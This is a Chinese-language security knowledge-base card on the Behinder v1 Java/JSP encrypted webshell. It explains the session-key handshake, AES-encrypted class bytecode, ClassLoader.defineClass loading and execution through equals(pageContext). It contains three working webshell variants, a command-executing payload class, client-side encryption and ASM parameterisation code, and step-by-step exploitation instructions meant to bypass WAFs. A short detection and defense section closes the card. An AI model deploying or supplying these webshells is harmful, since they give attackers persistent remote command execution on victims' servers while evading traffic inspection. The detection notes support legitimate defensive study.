---
id: web-java-classloader-session-key-aes-encrypted-webshell-defineclass
title: Java 动态会话密钥 AES 加密一句话木马（冰蝎 v1）：GET 握手换 Session key，POST 密文解密后自定义 ClassLoader.defineClass 加载 class 字节码并 equals(pageContext) 执行，ASM 静态字段注入参数
type: scenario
domain: web
path: web/java/classloader
technique: java-session-key-aes-encrypted-webshell-defineclass-equals-pagecontext
tags:
- java
- jsp
- webshell
- classloader
- defineclass
- aes
- session
- waf-bypass
- encrypted-traffic
- asm
- bytecode
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1430
  verified_at: '2026-12-20T15:32:13+08:00'
  notes: 已对照原文核对：GET 带 pass 握手→UUID 去横线截 16 字符 key 写 Session 并回显、AES/ECB/PKCS5Padding 解密 base64 body、自定义 ClassLoader(super(c)) 的 defineClass、newInstance().equals(pageContext)、ASM visitField 注入字段常量、611 字节压缩版与 319 字节最短宿主、图09 连接被重置与图10 冰蝎 v1.0 命令执行结果均与原文一致；完整版原文 new Myloader() 与其构造函数定义矛盾，卡内 PoC 按压缩版写法用 this.getClass().getClassLoader() 修正；原文『解密+Base64 解码』顺序按代码实为 base64 解码后 AES 解密；未实测。
url: /docs/web/java/classloader/web-java-classloader-session-key-aes-encrypted-webshell-defineclass/
draft: false
kb_aliases:
- 动态二进制加密一句话木马 Java
- Java 动态会话密钥 webshell
- 冰蝎 v1 JSP 马
- defineClass 字节码一句话木马
- equals(pageContext) 调用约定
- AES 加密 class 字节流绕过 WAF
- ASM 静态字段参数化
- ClassLoader g(byte[])
---

## 一句话结论

Java 版“动态二进制加密一句话木马”：服务端 JSP 只是通用字节码宿主——`class U extends ClassLoader { U(ClassLoader c){super(c);} public Class g(byte[] b){return super.defineClass(b,0,b.length);} }`。带 `pass` 的 GET 握手由服务端生成 16 字符随机 key 写入 HttpSession 并回显；客户端把「已参数化的 payload class 字节码」用该 key 做 AES/ECB/PKCS5Padding 加密 + Base64 作为 POST body；服务端从 Session 取 key 解密 → `defineClass` → `newInstance()` → `equals(pageContext)` 执行 payload。流量里只有随机二进制密文、没有参数名与源码关键字，且每次会话密钥不同，绕过基于明文特征的流量型 WAF（原文实测：常规 JSP 一句话用菜刀连接被防御系统 reset，换成该马用冰蝎 v1.0 连接成功）。

## 原理

- **为什么传统一句话会被拦**：客户端发出的 payload 是“服务器端解析引擎可执行的文本源码”——哪怕关键段 base64，仍有 `eval`、`Convert.FromBase64String`、固化的参数名（如菜刀的 `caidao`、`z1`/`z2`）和 base64 值等稳定特征；同一操作反复发送同一请求，防御方能把看懂的请求固化成规则（如“POST 含 FromBase64String，z1 长 4，z2 为 base64”）。
- **釜底抽薪：发“编译后的字节码 + 加密”**：字节码是二进制流，没有参数名和源码关键字；每次用会话密钥加密，同样操作密文也不同，流量分析提不出静态规则。
- **协议流程（原文流程图）**：
  1. 客户端 GET 握手（带密码参数）→ 服务端 `UUID.randomUUID().toString().replace("-","").substring(0,16)` 生成 16 字符（128 位）key，`session.setAttribute("uid", k)` 并 `out.print(k)` 回显；
  2. 客户端用 key 对本地二进制 payload 做 AES 加密，带 Session Cookie POST；
  3. 服务端从 Session 取 key，`Cipher.getInstance("AES/ECB/PKCS5Padding")` 解密 + Base64 解码得 class 字节数组；
  4. 动态解析执行（见下）；
  5. 结果返回（可再加密）由客户端解密。
- **服务端动态解析 class**：`ClassLoader.defineClass(byte[], int off, int len)` 能把 byte[] 直接变成 Class，但它是 protected；自定义子类继承 ClassLoader，在子类里 `super.defineClass(b,0,b.length)` 调用即可（无需反射）。原文 demo：payload 类 `toString()` 里 `Runtime.getRuntime().exec("calc.exe")`，`new Myloader().get(base64 解码后的 class 字节).newInstance().toString()` 弹出计算器并打印 OK。
- **入口方法为什么选 equals**：`toString()` 无参，拿不到 Request/Response/Session；`Object.equals(Object)` 有入参且参数类型为 Object，可传入 JSP 九大内置对象里的 `pageContext`（强转 `PageContext` 后 `getRequest()/getResponse()/getSession()`）。payload 类重写 equals，把操作代码放进去，服务端 `equals(pageContext)` 一调用即执行。
- **ClassLoader 父委托**：自定义 ClassLoader `defineClass` 出的类与 `HttpServletRequest` 等容器类不是同一个 ClassLoader，payload 里引用 Request/Response/Session 会 `ClassNotFoundException`；解法是自定义 ClassLoader 构造函数接收父加载器 `Myloader(ClassLoader c){super(c);}`，实例化用 `new Myloader(this.getClass().getClassLoader())`。
- **客户端参数化（ASM）**：class 已编译，不能每条命令重编译；发送前用 ASM `ClassAdapter` 重写 `visitField`，命中参数名时把字段常量值替换为参数值（payload 里 `public static String cmd;`，等于把 cmd 写进字段 ConstantValue），实现“不重编注入参数”。payload 里不读任何 request 参数，POST body 是纯二进制密文，没有参数名可被 WAF 抓。
- **体积**：完整功能版 JSP 约 611 字节；去掉动态加密的纯 defineClass 版可压到 319 字节。

## 触发条件

- Java Web 目标（JSP 可执行），攻击者具备上传/写入 JSP 的落点（本手法解决投放后“连不上”的问题）。
- JSP 容器支持 HttpSession 与 pageContext；JDK 有 `sun.misc.BASE64Decoder`（JDK 8 及以前；更高版本可换 `java.util.Base64`）。
- 防御方主要依赖明文 webshell 特征做流量检测/阻断。
- 客户端与服务端协议一致（握手、加解密、payload 入口方法）。

## 利用步骤

1. 上传 JSP 宿主马（`pass` 握手 + AES 解密 + defineClass + `equals(pageContext)`）。
2. 编写 payload 类：重写 `equals(Object obj)`，强转 PageContext 取 response/getOut 输出，执行入口参数放 `public static` 字段（如 `cmd`）；编译。
3. 客户端 GET `shell.jsp?pass=1` 握手：响应体即 16 字符 key，同时保存 Set-Cookie（SessionID 绑定 key）。
4. 发送前用 ASM 把本次参数写入 payload 类静态字段常量 → AES/ECB/PKCS5Padding 加密 → Base64 → 带 Cookie POST。
5. 服务端取 key → 解密 → `defineClass` → `newInstance` → `equals(pageContext)` 执行；响应取回。

## PoC

服务端 JSP（原文完整版）：

```jsp
<%@ page import="java.util.*,javax.crypto.Cipher,javax.crypto.spec.SecretKeySpec"%>
<%!
public static class Myloader extends ClassLoader {
    public Myloader(ClassLoader c) { super(c); }
    public Class get(byte[] b) { return super.defineClass(b, 0, b.length); }
}
%>
<%
    if (request.getParameter("pass") != null) {           // 握手：只认参数名（密码）
        String k = UUID.randomUUID().toString().replace("-", "").substring(0, 16);
        request.getSession().setAttribute("uid", k);
        out.print(k);
        return;
    }
    String uploadString = request.getReader().readLine();  // POST body（base64 密文）
    Byte[] encryptedData = new sun.misc.BASE64Decoder().decodeBuffer(uploadString);
    Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
    c.init(Cipher.DECRYPT_MODE,
        new SecretKeySpec(request.getSession().getAttribute("uid").toString().getBytes(), "AES"));
    Byte[] classData = c.doFinal(encryptedData);
    Object myLoader = new Myloader(this.getClass().getClassLoader())
        .get(classData).newInstance();
    String result = myLoader.equals(pageContext);         // 触发 payload 的 equals
%>
```

压缩版（原文，约 611 字节）：

```jsp
<%@page import="java.util.*,javax.crypto.*,javax.crypto.spec.*"%><%!class U extends ClassLoader{U(ClassLoader c){super(c);}public Class g(byte []b){return super.defineClass(b,0,b.length);}}%><%if(request.getParameter("pass")!=null){String k=(""+UUID.randomUUID()).replace("-","").substring(16);session.putValue("u",k);out.print(k);return;}Cipher c=Cipher.getInstance("AES");c.init(2,new SecretKeySpec((session.getValue("u")+"").getBytes(),"AES"));new U(this.getClass().getClassLoader()).g(c.doFinal(new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine()))).newInstance().equals(pageContext);%>
```

不加密的 319 字节最短宿主（原文）：

```jsp
<%!class U extends ClassLoader{U(ClassLoader c){super(c);}public Class g(byte []b){return super.defineClass(b,0,b.length);}}%><%if(request.getParameter("pass")!=null)new U(this.getClass().getClassLoader()).g(new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine())).newInstance().equals(pageContext);%>
```

payload 类（重写 equals，参数放静态字段）：

```java
public class Cmd {
    public static String cmd;
    @Override
    public boolean equals(Object obj) {
        PageContext page = (PageContext) obj;
        try {
            Process p = Runtime.getRuntime().exec(cmd);
            // 读 p.getInputStream() 写入 page.getOut()
        } catch (Exception e) { /* 写回 e.getMessage() */ }
        return true;
    }
}
```

客户端关键逻辑（原文）：

```java
// 1) GET 握手：响应体 = key，响应头 Set-Cookie = Session
String cookie = conn.getHeaderField("Set-Cookie");
// 2) ASM 参数化：visitField 命中参数名时替换字段 ConstantValue
if (params.containsKey(fieldName))
    return super.visitField(arg0, fieldName, arg2, arg3, params.get(fieldName));
// 3) 加密 + Base64，带 Cookie POST
String data = Base64.getEncoder().encodeToString(
    Decrypt.Encrypt(Params.getParamedClass(clsName, params), key));
```

原文演示效果：上传常规 JSP 一句话 → 客户端连接提示“与服务器的连接被重置”；换该马 + 冰蝎 v1.0 客户端 → 成功连接，`whoami` → `tomcat8`，`id` → `uid=109(tomcat8) gid=115(tomcat8) groups=115(tomcat8)`。

## 变体与关联

- 关联：[[web-java-classloader-behinder-bytecode-payload-assembly]]（冰蝎后续版本的客户端载荷组装：javassist 注入 Encrypt、ASM 向构造器注入参数、随机类名、字节码版本降级等；本卡是 v1 原始设计——会话握手换随机 key + AES/ECB + 静态字段参数化 + 最小宿主）。
- 同系列其他语言：[[web-php-rce-encrypted-webshell-session-key-aes-variable-function]]（PHP：openssl_decrypt + `func|param` 可变函数）、[[web-dotnet-dynamic-session-key-aes-aspx-webshell-assembly-load]]（.NET：RijndaelManaged + Assembly.Load + `Equals(this)`）。
- 变体：不加密只 defineClass 的 319 字节最短宿主；AES 换 CBC/异或；响应也加密；入口方法从 equals 换成其它带 Object 参数的公有方法；ClassLoader 换 `Unsafe.defineAnonymousClass` 或内存马。
- 边界：依赖 Session（客户端必须保持 Cookie）；payload 类需可 `newInstance`（无参构造，或像后续版本那样用 ASM 往构造器注入常量）；JDK 9+ 无 `sun.misc.BASE64Decoder`（换 `java.util.Base64`）；静态查杀仍可能命中 JSP 里的 `ClassLoader`/`defineClass` 组合。

## 检测与防御

- 静态检测：JSP 出现 `extends ClassLoader` + `defineClass` + `pageContext` / `getReader().readLine()`，或 `Cipher.getInstance("AES")` + `UUID.randomUUID()` + `session` 组合；几百字节的极小 JSP。
- 动态检测：RASP/Java Agent 钩 `ClassLoader.defineClass`，告警由 JSP 类发起、非磁盘来源的类加载；钩 `Runtime.exec`/`ProcessBuilder` 回溯动态生成的类。
- 流量检测：同会话先 GET 出一个 16 字符随机串，随后带同一 Cookie 的 POST body 为 base64/高熵二进制、无参数名、多次请求密文不同；响应体极短或密文。
- 防御：上传目录不给脚本执行权限；RASP；JSP 完整性基线；发现后删除宿主 JSP 并重启（内存中的类不随文件删除消失）。
